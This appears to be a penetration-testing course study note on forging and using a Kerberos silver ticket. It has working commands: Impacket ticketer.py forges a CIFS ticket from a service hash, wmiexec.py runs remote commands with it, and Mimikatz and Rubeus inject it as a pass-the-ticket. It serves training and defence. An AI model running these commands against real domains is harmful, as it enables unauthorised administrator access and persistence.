---
title: 'Silver ticket: generation and use'
description: Generate a Kerberos service ticket with a service account hash, then
  validate its use from Linux or Windows.
tags:
  - pentest
  - active-directory
  - domain-dominance
  - persistence
  - kerberos
  - silver-ticket
  - impacket
  - mimikatz
  - sec560
  - oscp
course: SEC560 — Enterprise Penetration Testing
topic: Silver Ticket
---

# Silver ticket: generation and use

> [!info] Topic
> **Silver Ticket** — how to **generate** a silver ticket with Impacket and then **load/use** it on Linux or Windows. See [[OSCP/06-Active-Directory/07-Kerberos-Study-Notes#Silver Ticket|the service-ticket overview]] for why the attack works.

---

## Generating a silver ticket with Impacket

Use `ticketer.py` from Impacket. General syntax:

```text
ticketer.py -nthash nt_hash -domain-sid domain_sid -domain domain_name -spn service_spn user_name
```

| Argument | Meaning |
|---|---|
| `-nthash` | Target **service's** password hash |
| `-domain-sid` | Domain SID (e.g., `S-1-5-21-1339291983-1349129144-367733775`) |
| `-domain` | Full domain name |
| `-spn` | SPN of the **target service** |
| `user_name` | Username in the forged ticket — **does not have to exist** |

> [!note]
> After generating the ticket you still need to **load it into memory (Windows)** or **tell Linux to use it**.

---

## Worked example (end-to-end)

Scenario — forge a silver ticket for the **CIFS** service on `file01.hiboxy.com` so we can reach its SMB shares as `Administrator`.

| Value | What it is |
|---|---|
| `b18b5de48c3e244b1a4c6e6f4f4b2c1d` | NT hash of the **CIFS service / machine account** (example) |
| `S-1-5-21-1339291983-1349129144-367733775` | Domain SID |
| `hiboxy.com` | Domain name |
| `cifs/file01.hiboxy.com` | Target service SPN |
| `Administrator` | Username to put in the forged ticket |

### 1. Generate the ticket

```text
ticketer.py -nthash b18b5de48c3e244b1a4c6e6f4f4b2c1d -domain-sid S-1-5-21-1339291983-1349129144-367733775 -domain hiboxy.com -spn cifs/file01.hiboxy.com Administrator
```

This writes a credential cache named `Administrator.ccache` in the current directory.

### 2A. use it from Linux

```bash
export KRB5CCNAME=Administrator.ccache
wmiexec.py hiboxy.com/Administrator@file01.hiboxy.com -k -no-pass
```

### 2B. use it from Windows

Windows tools (Mimikatz / Rubeus) expect a `.kirbi`, not a `.ccache`, so convert first:

```text
ticketConverter.py Administrator.ccache Administrator.kirbi
```

Then load into memory:

```text
kerberos::ptt Administrator.kirbi
```

or

```powershell
Rubeus.exe ptt /ticket:Administrator.kirbi
```

> [!tip]
> You can make `ticketer.py` emit a kirbi directly in some workflows, but `ticketConverter.py` (also from Impacket) is the reliable way to go `.ccache` ↔ `.kirbi` in either direction.

---

## Silver ticket use (reference)

### Linux

1. Set the `KRB5CCNAME` environment variable to point Linux at the ticket when authenticating:

   ```bash
   export KRB5CCNAME=TGS_ccache_file
   ```

2. Use any Kerberos-capable tool (Impacket supports Kerberos):

   ```text
   wmiexec.py domain/user@hostname -k -no-pass
   ```

   - Specify domain, username, and target hostname.
   - `-k` → use **Kerberos** to authenticate.
   - `-no-pass` → no password needed (we're using the ticket).

### Windows

- Load the ticket with **Mimikatz** (pass-the-ticket):

  ```text
  kerberos::ptt ticket_file
  ```

  > [!tip] Mimikatz can **generate** the silver ticket too (not just load it).
- Or load with **Rubeus** (Kerberos attack toolkit):

  ```powershell
  Rubeus.exe ptt /ticket:ticket_file
  ```

- Once loaded, **almost every tool will use the ticket in memory** — attack tools or normal admin tools (e.g., MSSQL admin tools) — since Kerberos auth is expected in the Windows domain.

## See also

- [[OSCP/06-Active-Directory/07-Kerberos-Study-Notes#Silver Ticket|Service Ticket and PAC (Silver Ticket)]]
- [[OSCP/06-Active-Directory/08-Golden-Ticket|Golden Ticket]]
- [[OSCP/06-Active-Directory/07-Kerberos-Study-Notes|Kerberos]]
- [[OSCP/Reference/Active-Directory#Impacket Reference|Impacket]]
- [[OSCP/Reference/Credentials#mimikatz|Mimikatz]]
- [[OSCP/Reference/Active-Directory#Pass the Hash|Pass the Hash]]
